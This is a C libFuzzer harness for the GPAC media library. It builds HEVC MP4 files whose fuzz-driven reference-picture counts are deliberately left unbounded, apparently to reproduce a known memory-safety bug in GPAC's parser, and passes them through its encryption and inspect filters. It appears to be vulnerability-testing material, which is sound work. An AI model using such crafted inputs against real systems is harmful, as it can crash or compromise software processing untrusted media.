#include <stdio.h>
#include <unistd.h>
#include <gpac/filters.h>
#include <gpac/constants.h>

#include <stdint.h>
#include <stddef.h>
#include <string.h>

typedef struct {
    uint8_t bytes[32768];
    size_t len;
    int failed;
} Buffer;

typedef struct {
    uint8_t bytes[2048];
    size_t bits;
    int failed;
} BitWriter;

static void emit8(Buffer *b, uint32_t value)
{
    if (b->len >= sizeof(b->bytes)) {
        b->failed = 1;
        return;
    }
    b->bytes[b->len++] = (uint8_t)value;
}

static void emit16(Buffer *b, uint32_t value)
{
    emit8(b, value >> 8);
    emit8(b, value);
}

static void emit32(Buffer *b, uint32_t value)
{
    emit8(b, value >> 24);
    emit8(b, value >> 16);
    emit8(b, value >> 8);
    emit8(b, value);
}

static void emit_bytes(Buffer *b, const uint8_t *p, size_t n)
{
    if (b->failed || n > sizeof(b->bytes) - b->len) {
        b->failed = 1;
        return;
    }
    memcpy(b->bytes + b->len, p, n);
    b->len += n;
}

static void patch32(Buffer *b, size_t at, uint32_t value)
{
    if (at > b->len || b->len - at < 4) {
        b->failed = 1;
        return;
    }
    b->bytes[at] = (uint8_t)(value >> 24);
    b->bytes[at + 1] = (uint8_t)(value >> 16);
    b->bytes[at + 2] = (uint8_t)(value >> 8);
    b->bytes[at + 3] = (uint8_t)value;
}

static size_t begin_box(Buffer *b, const char type[4])
{
    size_t at = b->len;
    emit32(b, 0);
    emit_bytes(b, (const uint8_t *)type, 4);
    return at;
}

static void end_box(Buffer *b, size_t at)
{
    if (b->len < at || b->len - at > UINT32_MAX) {
        b->failed = 1;
        return;
    }
    patch32(b, at, (uint32_t)(b->len - at));
}

static void put_bits(BitWriter *w, uint32_t value, unsigned count)
{
    unsigned i;
    for (i = count; i != 0; --i) {
        size_t byte = w->bits / 8;
        if (byte >= sizeof(w->bytes)) {
            w->failed = 1;
            return;
        }
        if (!(w->bits & 7))
            w->bytes[byte] = 0;
        w->bytes[byte] |= (uint8_t)(((value >> (i - 1)) & 1U)
                                     << (7 - (w->bits & 7)));
        ++w->bits;
    }
}

static void put_ue(BitWriter *w, uint32_t value)
{
    uint32_t code = value + 1;
    unsigned width = 0;
    uint32_t tmp = code;
    while (tmp) {
        ++width;
        tmp >>= 1;
    }
    put_bits(w, 0, width - 1);
    put_bits(w, code, width);
}

static void finish_rbsp(BitWriter *w)
{
    put_bits(w, 1, 1);
    while (w->bits & 7)
        put_bits(w, 0, 1);
}

static void profile_tier_level(BitWriter *w)
{
    put_bits(w, 1, 8);
    put_bits(w, 0x60000000U, 32);
    put_bits(w, 0, 32);
    put_bits(w, 0, 12);
    put_bits(w, 120, 8);
}

/* Add a two-byte HEVC NAL header and escape its RBSP. */
static size_t make_nal(uint8_t *dst, size_t capacity, unsigned type,
                       const BitWriter *w)
{
    size_t i, n = 0;
    unsigned zeros = 0;

    if (w->failed || capacity < 2)
        return 0;
    dst[n++] = (uint8_t)(type << 1);
    dst[n++] = 1;

    for (i = 0; i < (w->bits + 7) / 8; ++i) {
        uint8_t c = w->bytes[i];
        if (zeros >= 2 && c <= 3) {
            if (n == capacity)
                return 0;
            dst[n++] = 3;
            zeros = 0;
        }
        if (n == capacity)
            return 0;
        dst[n++] = c;
        zeros = c ? 0 : zeros + 1;
    }
    return n;
}

static size_t make_vps(uint8_t *dst, size_t capacity)
{
    BitWriter w = {{0}, 0, 0};
    put_bits(&w, 0, 4);
    put_bits(&w, 3, 2);
    put_bits(&w, 0, 6);
    put_bits(&w, 0, 3);
    put_bits(&w, 1, 1);
    put_bits(&w, 0xffff, 16);
    profile_tier_level(&w);
    put_bits(&w, 1, 1);
    put_ue(&w, 3);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_bits(&w, 0, 6);
    put_ue(&w, 0);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    finish_rbsp(&w);
    return make_nal(dst, capacity, 32, &w);
}

static size_t make_sps(uint8_t *dst, size_t capacity)
{
    BitWriter w = {{0}, 0, 0};
    put_bits(&w, 0, 4);
    put_bits(&w, 0, 3);
    put_bits(&w, 1, 1);
    profile_tier_level(&w);
    put_ue(&w, 0);
    put_ue(&w, 1);
    put_ue(&w, 64);
    put_ue(&w, 64);
    put_bits(&w, 0, 1);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_bits(&w, 1, 1);
    put_ue(&w, 3);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_ue(&w, 3);
    put_ue(&w, 0);
    put_ue(&w, 3);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_bits(&w, 0, 1);
    put_bits(&w, 1, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_ue(&w, 0);               /* RPS is carried in the slice. */
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 1, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    finish_rbsp(&w);
    return make_nal(dst, capacity, 33, &w);
}

static size_t make_pps(uint8_t *dst, size_t capacity)
{
    BitWriter w = {{0}, 0, 0};
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 3);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_ue(&w, 0);
    put_ue(&w, 0);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 1, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    put_ue(&w, 0);
    put_bits(&w, 0, 1);
    put_bits(&w, 0, 1);
    finish_rbsp(&w);
    return make_nal(dst, capacity, 34, &w);
}

static size_t make_slice(uint8_t *dst, size_t capacity,
                         const uint8_t *data, size_t size)
{
    BitWriter w = {{0}, 0, 0};
    size_t i;
    uint32_t negative = data[0];
    uint32_t positive = data[1];

    put_bits(&w, 1, 1);           /* first_slice_segment_in_pic_flag */
    put_ue(&w, 0);                /* PPS 0 */
    put_ue(&w, 1);                /* P slice, not an I slice */
    put_bits(&w, size > 2 ? data[2] & 15 : 0, 4);

    /* Explicit short-term RPS. Do not restrict either fuzzed count to
       the parser's fixed-size reference-picture arrays. */
    put_ue(&w, negative);
    put_ue(&w, positive);
    for (i = 0; i < (size_t)negative + positive; ++i) {
        put_ue(&w, 0);
        put_bits(&w, size > 3 ? (data[3 + i % (size - 3)] & 1) : 1, 1);
    }

    put_bits(&w, 0, 1);
    put_ue(&w, 0);
    put_ue(&w, 0);
    finish_rbsp(&w);
    return make_nal(dst, capacity, 1, &w);
}

static void emit_matrix(Buffer *b)
{
    static const uint32_t matrix[9] = {
        0x00010000, 0, 0, 0, 0x00010000, 0,
        0, 0, 0x40000000
    };
    unsigned i;
    for (i = 0; i < 9; ++i)
        emit32(b, matrix[i]);
}

static void emit_hvcc_array(Buffer *b, unsigned type,
                            const uint8_t *nal, size_t length)
{
    emit8(b, 0x80 | type);
    emit16(b, 1);
    emit16(b, (uint32_t)length);
    emit_bytes(b, nal, length);
}

static void emit_sample_nal(Buffer *b, const uint8_t *nal, size_t length)
{
    emit32(b, (uint32_t)length);
    emit_bytes(b, nal, length);
}

/* The input to cecrypt is an ordinary, unencrypted HEVC MP4. The CENC
   filter receives its encryption metadata separately through cfile. */
static int make_mp4(Buffer *b, const uint8_t *vps, size_t nv,
                    const uint8_t *sps, size_t ns,
                    const uint8_t *pps, size_t np,
                    const uint8_t *slice, size_t nl)
{
    size_t ftyp, moov, mvhd, trak, tkhd, mdia, mdhd, hdlr;
    size_t minf, vmhd, dinf, dref, url, stbl, stsd, hvc1, hvcc;
    size_t stts, stsc, stsz, stco, stco_offset, mdat;
    size_t sample_size = nv + ns + np + nl + 16;
    unsigned i;

    memset(b, 0, sizeof(*b));

    ftyp = begin_box(b, "ftyp");
    emit_bytes(b, (const uint8_t *)"isom", 4);
    emit32(b, 0x200);
    emit_bytes(b, (const uint8_t *)"isomiso6mp41hvc1", 16);
    end_box(b, ftyp);

    moov = begin_box(b, "moov");
    mvhd = begin_box(b, "mvhd");
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 1000);
    emit32(b, 1000);
    emit32(b, 0x00010000);
    emit16(b, 0x0100);
    emit16(b, 0);
    emit32(b, 0);
    emit32(b, 0);
    emit_matrix(b);
    for (i = 0; i < 6; ++i)
        emit32(b, 0);
    emit32(b, 2);
    end_box(b, mvhd);

    trak = begin_box(b, "trak");
    tkhd = begin_box(b, "tkhd");
    emit32(b, 7);
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 1);
    emit32(b, 0);
    emit32(b, 1000);
    emit32(b, 0);
    emit32(b, 0);
    emit16(b, 0);
    emit16(b, 0);
    emit16(b, 0);
    emit16(b, 0);
    emit_matrix(b);
    emit32(b, 64 << 16);
    emit32(b, 64 << 16);
    end_box(b, tkhd);

    mdia = begin_box(b, "mdia");
    mdhd = begin_box(b, "mdhd");
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 1000);
    emit32(b, 1000);
    emit16(b, 0x55c4);
    emit16(b, 0);
    end_box(b, mdhd);

    hdlr = begin_box(b, "hdlr");
    emit32(b, 0);
    emit32(b, 0);
    emit_bytes(b, (const uint8_t *)"vide", 4);
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 0);
    emit_bytes(b, (const uint8_t *)"HEVC", 5);
    end_box(b, hdlr);

    minf = begin_box(b, "minf");
    vmhd = begin_box(b, "vmhd");
    emit32(b, 1);
    for (i = 0; i < 4; ++i)
        emit16(b, 0);
    end_box(b, vmhd);

    dinf = begin_box(b, "dinf");
    dref = begin_box(b, "dref");
    emit32(b, 0);
    emit32(b, 1);
    url = begin_box(b, "url ");
    emit32(b, 1);
    end_box(b, url);
    end_box(b, dref);
    end_box(b, dinf);

    stbl = begin_box(b, "stbl");
    stsd = begin_box(b, "stsd");
    emit32(b, 0);
    emit32(b, 1);
    hvc1 = begin_box(b, "hvc1");
    for (i = 0; i < 6; ++i)
        emit8(b, 0);
    emit16(b, 1);
    emit16(b, 0);
    emit16(b, 0);
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 0);
    emit16(b, 64);
    emit16(b, 64);
    emit32(b, 0x00480000);
    emit32(b, 0x00480000);
    emit32(b, 0);
    emit16(b, 1);
    for (i = 0; i < 32; ++i)
        emit8(b, 0);
    emit16(b, 24);
    emit16(b, 0xffff);

    hvcc = begin_box(b, "hvcC");
    emit8(b, 1);
    emit8(b, 1);
    emit32(b, 0x60000000);
    emit32(b, 0);
    emit16(b, 0);
    emit8(b, 120);
    emit16(b, 0xf000);
    emit8(b, 0xfc);
    emit8(b, 0xfd);
    emit8(b, 0xf8);
    emit8(b, 0xf8);
    emit16(b, 0);
    emit8(b, 0x0f);              /* Four-byte NAL length prefixes. */
    emit8(b, 3);
    emit_hvcc_array(b, 32, vps, nv);
    emit_hvcc_array(b, 33, sps, ns);
    emit_hvcc_array(b, 34, pps, np);
    end_box(b, hvcc);
    end_box(b, hvc1);
    end_box(b, stsd);

    stts = begin_box(b, "stts");
    emit32(b, 0);
    emit32(b, 1);
    emit32(b, 1);
    emit32(b, 1000);
    end_box(b, stts);

    stsc = begin_box(b, "stsc");
    emit32(b, 0);
    emit32(b, 1);
    emit32(b, 1);
    emit32(b, 1);
    emit32(b, 1);
    end_box(b, stsc);

    stsz = begin_box(b, "stsz");
    emit32(b, 0);
    emit32(b, 0);
    emit32(b, 1);
    emit32(b, (uint32_t)sample_size);
    end_box(b, stsz);

    stco = begin_box(b, "stco");
    emit32(b, 0);
    emit32(b, 1);
    stco_offset = b->len;
    emit32(b, 0);
    end_box(b, stco);

    end_box(b, stbl);
    end_box(b, minf);
    end_box(b, mdia);
    end_box(b, trak);
    end_box(b, moov);

    mdat = begin_box(b, "mdat");
    patch32(b, stco_offset, (uint32_t)b->len);
    emit_sample_nal(b, vps, nv);
    emit_sample_nal(b, sps, ns);
    emit_sample_nal(b, pps, np);
    emit_sample_nal(b, slice, nl);
    end_box(b, mdat);

    return !b->failed;
}

int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{
    static int initialized;
    char input_name[256], mp4_name[256], drm_name[256], crypt_filter[512];
    GF_FilterSession *fs;
    GF_Err e;
    FILE *fp;

    if (!initialized) {
        gf_log_set_tool_level(GF_LOG_RTI, GF_LOG_DEBUG);
        initialized = 1;
    }

    /* Exercise the CENC clear-byte route before the PoC's original
       inspect route: the latter can crash on the vulnerable checkout. */
    if (size >= 2) {
        uint8_t vps[2048], sps[2048], pps[2048], slice[2048];
        size_t nv = make_vps(vps, sizeof(vps));
        size_t ns = make_sps(sps, sizeof(sps));
        size_t np = make_pps(pps, sizeof(pps));
        size_t nl = make_slice(slice, sizeof(slice), data, size);
        Buffer mp4;

        if (nv && ns && np && nl &&
            make_mp4(&mp4, vps, nv, sps, ns, pps, np, slice, nl)) {
            snprintf(mp4_name, sizeof(mp4_name),
                     "/tmp/libfuzzer.cenc.%d.mp4", (int)getpid());
            snprintf(drm_name, sizeof(drm_name),
                     "/tmp/libfuzzer.cenc.%d.xml", (int)getpid());
            snprintf(crypt_filter, sizeof(crypt_filter),
                     "cecrypt:cfile=%s", drm_name);

            fp = fopen(drm_name, "wb");
            if (fp) {
                static const char config[] =
                    "<GPACDRM type=\"CENC AES-CTR\">"
                    "<CrypTrack trackID=\"1\" IsEncrypted=\"1\" "
                    "IV_size=\"8\" "
                    "first_IV=\"0x0000000000000000\" "
                    "key=\"0x00112233445566778899aabbccddeeff\" "
                    "KID=\"0x00112233445566778899aabbccddeeff\" "
                    "selectiveType=\"none\"/>"
                    "</GPACDRM>";
                fwrite(config, sizeof(config) - 1, 1, fp);
                fclose(fp);

                fp = fopen(mp4_name, "wb");
                if (fp) {
                    fwrite(mp4.bytes, mp4.len, 1, fp);
                    fclose(fp);

                    fs = gf_fs_new_defaults(0);
                    if (fs) {
                        gf_fs_load_source(fs, mp4_name, NULL, NULL, &e);
                        gf_fs_load_filter(fs, crypt_filter, &e);
                        gf_fs_load_filter(fs, "inspect", &e);
                        gf_fs_run(fs);
                        gf_fs_del(fs);
                    }
                    unlink(mp4_name);
                }
                unlink(drm_name);
            }
        }
    }

    /* Preserve the recorded PoC's exact bytes-to-source mapping. */
    snprintf(input_name, sizeof(input_name),
             "/tmp/libfuzzer.%d", (int)getpid());
    fp = fopen(input_name, "wb");
    if (!fp)
        return 0;
    fwrite(data, size, 1, fp);
    fclose(fp);

    fs = gf_fs_new_defaults(0);
    if (fs) {
        gf_fs_load_source(fs, input_name, NULL, NULL, &e);
        gf_fs_load_filter(fs, "inspect:deep:analyze=bs", &e);
        gf_fs_run(fs);
        gf_fs_del(fs);
    }
    unlink(input_name);
    return 0;
}